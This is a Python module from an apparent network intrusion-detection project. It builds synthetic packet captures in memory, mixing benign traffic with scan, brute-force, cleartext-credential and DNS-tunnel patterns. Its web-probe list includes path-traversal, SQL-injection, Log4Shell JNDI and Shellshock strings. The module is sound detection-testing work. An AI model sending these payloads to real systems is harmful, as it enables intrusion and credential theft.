"""Deterministic synthetic traffic, built entirely in memory.

This module constructs Ethernet frames with dpkt and returns them as
``(timestamp, bytes)`` records (or writes them to a pcap). **Nothing is ever
transmitted** - there is no socket code here. Addresses come from private
(RFC 1918) and documentation (RFC 5737 TEST-NET) ranges so the sample can
never be confused with real hosts.

The "malicious" patterns are shaped like what an IDS needs to recognise
(a SYN sweep's packet rhythm, repeated failed logins, suspicious strings in
requests) but carry no functional exploit payloads.
"""

from __future__ import annotations

import base64
import random
import socket
from dataclasses import dataclass, field
from pathlib import Path

import dpkt

from netsentinel.packets import ACK, FIN, PSH, RST, SYN, URG, write_pcap

_SRC_MAC = b"\x02\x00\x00\x00\x00\x01"
_DST_MAC = b"\x02\x00\x00\x00\x00\x02"

HOME_WEB = "192.168.10.20"
HOME_FTP = "192.168.10.30"
HOME_DNS = "192.168.10.1"
HOME_CLIENTS = ("192.168.10.11", "192.168.10.12", "192.168.10.13", "192.168.10.14")
EXTERNAL_WEB = "198.51.100.10"
SCANNER = "203.0.113.66"
BRUTE_FORCER = "203.0.113.77"
WEB_PROBER = "203.0.113.99"


def _ip_frame(src: str, dst: str, proto: int, l4: dpkt.Packet, ttl: int = 64) -> bytes:
    ip = dpkt.ip.IP(src=socket.inet_aton(src), dst=socket.inet_aton(dst), p=proto, ttl=ttl, data=l4)
    ip.len = 20 + len(bytes(l4))
    eth = dpkt.ethernet.Ethernet(
        src=_SRC_MAC, dst=_DST_MAC, type=dpkt.ethernet.ETH_TYPE_IP, data=ip
    )
    return bytes(eth)


def tcp_frame(
    src: str,
    dst: str,
    sport: int,
    dport: int,
    flags: int,
    seq: int = 0,
    ack: int = 0,
    payload: bytes = b"",
    ttl: int = 64,
) -> bytes:
    tcp = dpkt.tcp.TCP(
        sport=sport, dport=dport, flags=flags, seq=seq, ack=ack, win=64240, data=payload
    )
    return _ip_frame(src, dst, dpkt.ip.IP_PROTO_TCP, tcp, ttl)


def udp_frame(
    src: str, dst: str, sport: int, dport: int, payload: bytes = b"", ttl: int = 64
) -> bytes:
    udp = dpkt.udp.UDP(sport=sport, dport=dport, data=payload)
    udp.ulen = 8 + len(payload)
    return _ip_frame(src, dst, dpkt.ip.IP_PROTO_UDP, udp, ttl)


def icmp_echo_frame(src: str, dst: str, ident: int, seq: int, reply: bool = False) -> bytes:
    echo = dpkt.icmp.ICMP.Echo(id=ident, seq=seq, data=b"netsentinel-synthetic-ping")
    icmp = dpkt.icmp.ICMP(type=0 if reply else 8, code=0, data=echo)
    return _ip_frame(src, dst, dpkt.ip.IP_PROTO_ICMP, icmp)


def dns_message(
    name: str,
    qtype: int = dpkt.dns.DNS_A,
    txid: int = 0,
    response: bool = False,
    answer_ip: str | None = None,
) -> bytes:
    msg = dpkt.dns.DNS(id=txid)
    msg.qd = [dpkt.dns.DNS.Q(name=name, type=qtype, cls=dpkt.dns.DNS_IN)]
    if response:
        msg.op = dpkt.dns.DNS_RA
        msg.qr = dpkt.dns.DNS_R
        if answer_ip is not None:
            rr = dpkt.dns.DNS.RR(
                name=name,
                type=dpkt.dns.DNS_A,
                cls=dpkt.dns.DNS_IN,
                ttl=300,
                rdata=socket.inet_aton(answer_ip),
            )
            msg.an = [rr]
    return bytes(msg)


@dataclass
class TrafficBuilder:
    """Accumulates frames on a shared timeline; ``frames()`` returns them sorted."""

    seed: int = 7
    _frames: list[tuple[float, bytes]] = field(default_factory=list)

    def __post_init__(self) -> None:
        self.rng = random.Random(self.seed)

    def add(self, ts: float, frame: bytes) -> None:
        self._frames.append((ts, frame))

    def frames(self) -> list[tuple[float, bytes]]:
        return sorted(self._frames, key=lambda r: r[0])

    def ephemeral_port(self) -> int:
        return self.rng.randint(32768, 60999)

    # ------------------------------------------------------------------ sessions

    def tcp_session(
        self,
        t0: float,
        client: str,
        server: str,
        dport: int,
        exchanges: list[tuple[bytes, bytes]],
        rtt: float = 0.02,
        sport: int | None = None,
        close: bool = True,
    ) -> float:
        """Full handshake, request/response exchanges, FIN teardown. Returns end time."""
        sport = sport or self.ephemeral_port()
        cseq, sseq = self.rng.randint(1, 2**31), self.rng.randint(1, 2**31)
        t = t0
        self.add(t, tcp_frame(client, server, sport, dport, SYN, cseq))
        t += rtt / 2
        self.add(t, tcp_frame(server, client, dport, sport, SYN | ACK, sseq, cseq + 1))
        t += rtt / 2
        cseq += 1
        sseq += 1
        self.add(t, tcp_frame(client, server, sport, dport, ACK, cseq, sseq))
        for request, response in exchanges:
            t += self.rng.uniform(0.001, 0.01)
            if request:
                self.add(t, tcp_frame(client, server, sport, dport, PSH | ACK, cseq, sseq, request))
                cseq += len(request)
                t += rtt / 2
                self.add(t, tcp_frame(server, client, dport, sport, ACK, sseq, cseq))
            if response:
                t += self.rng.uniform(0.002, 0.03)
                self.add(
                    t, tcp_frame(server, client, dport, sport, PSH | ACK, sseq, cseq, response)
                )
                sseq += len(response)
                t += rtt / 2
                self.add(t, tcp_frame(client, server, sport, dport, ACK, cseq, sseq))
        if close:
            t += 0.005
            self.add(t, tcp_frame(client, server, sport, dport, FIN | ACK, cseq, sseq))
            t += rtt / 2
            self.add(t, tcp_frame(server, client, dport, sport, FIN | ACK, sseq, cseq + 1))
            t += rtt / 2
            self.add(t, tcp_frame(client, server, sport, dport, ACK, cseq + 1, sseq + 1))
        return t

    def http_get(
        self,
        t0: float,
        client: str,
        server: str,
        path: str = "/",
        headers: dict[str, str] | None = None,
        status: str = "200 OK",
        body_size: int = 512,
        port: int = 80,
    ) -> float:
        hdrs = {
            "Host": server,
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0",
            "Accept": "*/*",
        }
        hdrs.update(headers or {})
        req = f"GET {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items())
        body = b"x" * body_size
        resp = (
            f"HTTP/1.1 {status}\r\nContent-Type: text/html\r\nContent-Length: {len(body)}\r\n\r\n"
        ).encode() + body
        return self.tcp_session(t0, client, server, port, [((req + "\r\n").encode(), resp)])

    def dns_lookup(
        self,
        t0: float,
        client: str,
        name: str,
        qtype: int = dpkt.dns.DNS_A,
        answer_ip: str | None = "198.51.100.80",
        resolver: str = HOME_DNS,
    ) -> None:
        txid = self.rng.randint(0, 0xFFFF)
        sport = self.ephemeral_port()
        self.add(t0, udp_frame(client, resolver, sport, 53, dns_message(name, qtype, txid)))
        self.add(
            t0 + self.rng.uniform(0.003, 0.03),
            udp_frame(
                resolver,
                client,
                53,
                sport,
                dns_message(
                    name,
                    qtype,
                    txid,
                    response=True,
                    answer_ip=answer_ip if qtype == dpkt.dns.DNS_A else None,
                ),
            ),
        )


def generate_sample(seed: int = 7, t_base: float = 1_700_000_000.0) -> list[tuple[float, bytes]]:
    """Build the demo capture: ~2 minutes of benign traffic plus several attack-shaped patterns.

    Benign: web browsing (internal and external), DNS lookups.
    Suspicious: ICMP sweep, SYN port scan, NULL/XMAS probes, SSH connection
    brute force, FTP failed logins with cleartext credentials, HTTP basic auth
    over cleartext, web probes with traversal/SQLi/JNDI strings, DNS-tunnel-like
    lookups and an ANY query.
    """
    b = TrafficBuilder(seed=seed)
    rng = b.rng
    t0 = t_base

    # --- benign web browsing and DNS (spread across the whole capture)
    sites = ["www.example.com", "docs.example.org", "cdn.example.net", "intranet.example"]
    for i in range(30):
        t = t0 + rng.uniform(0, 115)
        client = rng.choice(HOME_CLIENTS)
        server = HOME_WEB if i % 3 else EXTERNAL_WEB
        b.dns_lookup(t, client, rng.choice(sites))
        b.http_get(
            t + 0.05,
            client,
            server,
            path=rng.choice(["/", "/index.html", "/api/status", "/static/app.js"]),
            body_size=rng.randint(200, 6000),
        )
    for _ in range(40):
        b.dns_lookup(t0 + rng.uniform(0, 118), rng.choice(HOME_CLIENTS), rng.choice(sites))

    # --- ICMP echo sweep across the home /24 (t+20s)
    for i, host in enumerate(range(1, 41)):
        dst = f"192.168.10.{host}"
        t = t0 + 20 + i * 0.05
        b.add(t, icmp_echo_frame(SCANNER, dst, ident=0x4242, seq=i))
        if dst in (HOME_WEB, HOME_DNS, HOME_FTP, *HOME_CLIENTS):
            b.add(t + 0.001, icmp_echo_frame(dst, SCANNER, ident=0x4242, seq=i, reply=True))

    # --- SYN port scan against the web server (t+30s): ports 1-300, 5 ms apart
    open_ports = {22, 80}
    scan_sport = 41000
    for i, port in enumerate(range(1, 301)):
        t = t0 + 30 + i * 0.005
        b.add(t, tcp_frame(SCANNER, HOME_WEB, scan_sport, port, SYN, seq=1000 + i))
        if port in open_ports:
            b.add(
                t + 0.0005,
                tcp_frame(HOME_WEB, SCANNER, port, scan_sport, SYN | ACK, seq=5000, ack=1001 + i),
            )
            b.add(t + 0.001, tcp_frame(SCANNER, HOME_WEB, scan_sport, port, RST, seq=1001 + i))
        else:
            b.add(
                t + 0.0005, tcp_frame(HOME_WEB, SCANNER, port, scan_sport, RST | ACK, ack=1001 + i)
            )

    # --- NULL and XMAS probes (t+45s)
    for i, port in enumerate((21, 23, 25, 110, 143, 443)):
        b.add(t0 + 45 + i * 0.01, tcp_frame(SCANNER, HOME_WEB, 41500 + i, port, 0))
        b.add(t0 + 46 + i * 0.01, tcp_frame(SCANNER, HOME_WEB, 41600 + i, port, FIN | PSH | URG))

    # --- SSH brute force: 20 short sessions in ~40 s (t+50s)
    for i in range(20):
        b.tcp_session(
            t0 + 50 + i * 2.0,
            BRUTE_FORCER,
            HOME_WEB,
            22,
            [
                (b"SSH-2.0-libssh_0.9.6\r\n", b"SSH-2.0-OpenSSH_9.6\r\n"),
                (bytes(rng.getrandbits(8) for _ in range(96)), b"\x00\x00\x00\x0c\x0a\x15"),
            ],
        )

    # --- FTP: six failed logins with cleartext credentials, then success (t+60s)
    ftp_exchanges: list[tuple[bytes, bytes]] = [(b"", b"220 netsentinel-demo FTP ready\r\n")]
    for attempt in range(6):
        ftp_exchanges.append((b"USER alice\r\n", b"331 Password required\r\n"))
        ftp_exchanges.append((f"PASS guess{attempt}\r\n".encode(), b"530 Login incorrect.\r\n"))
    ftp_exchanges.append((b"USER alice\r\n", b"331 Password required\r\n"))
    ftp_exchanges.append((b"PASS correct-horse\r\n", b"230 Login successful.\r\n"))
    ftp_exchanges.append((b"QUIT\r\n", b"221 Goodbye.\r\n"))
    b.tcp_session(t0 + 60, HOME_CLIENTS[1], HOME_FTP, 21, ftp_exchanges)

    # --- HTTP Basic auth over cleartext (t+70s)
    creds = base64.b64encode(b"alice:hunter2").decode()
    b.http_get(
        t0 + 70,
        HOME_CLIENTS[2],
        HOME_WEB,
        path="/admin",
        headers={"Authorization": f"Basic {creds}"},
    )

    # --- Web probes from an external host (t+80s). Inert strings only.
    probes: list[tuple[str, dict[str, str]]] = [
        ("/../../../../etc/passwd", {}),
        ("/item?id=1%20UNION%20SELECT%20username,password%20FROM%20users", {}),
        ("/search?q=test", {"User-Agent": "sqlmap/1.8 (https://sqlmap.org)"}),
        ("/", {"X-Api-Version": "${jndi:ldap://203.0.113.99/probe}"}),
        ("/cgi-bin/status", {"User-Agent": "() { :; }; echo netsentinel-test"}),
        ("/", {"User-Agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine)"}),
    ]
    for i, (path, hdrs) in enumerate(probes):
        b.http_get(
            t0 + 80 + i * 0.7,
            WEB_PROBER,
            HOME_WEB,
            path=path,
            headers=hdrs,
            status="404 Not Found",
            body_size=120,
        )

    # --- DNS-tunnel-like lookups: long encoded labels, TXT queries (t+90s)
    for i in range(30):
        label = base64.b32encode(rng.randbytes(35)).decode().rstrip("=").lower()
        b.dns_lookup(
            t0 + 90 + i * 0.2,
            HOME_CLIENTS[3],
            f"{label}.t{i}.tunnel.example",
            qtype=dpkt.dns.DNS_TXT,
            answer_ip=None,
        )
    b.dns_lookup(t0 + 97, HOME_CLIENTS[3], "hiddenservicexyz.onion")
    b.dns_lookup(t0 + 98, HOME_CLIENTS[0], "example.org", qtype=255, answer_ip=None)
    b.dns_lookup(t0 + 99, HOME_CLIENTS[0], "myhost.duckdns.org")

    return b.frames()


def write_sample(path: str | Path, seed: int = 7) -> int:
    return write_pcap(path, generate_sample(seed))


__all__ = [
    "ACK",
    "FIN",
    "PSH",
    "RST",
    "SYN",
    "URG",
    "TrafficBuilder",
    "dns_message",
    "generate_sample",
    "icmp_echo_frame",
    "tcp_frame",
    "udp_frame",
    "write_sample",
]
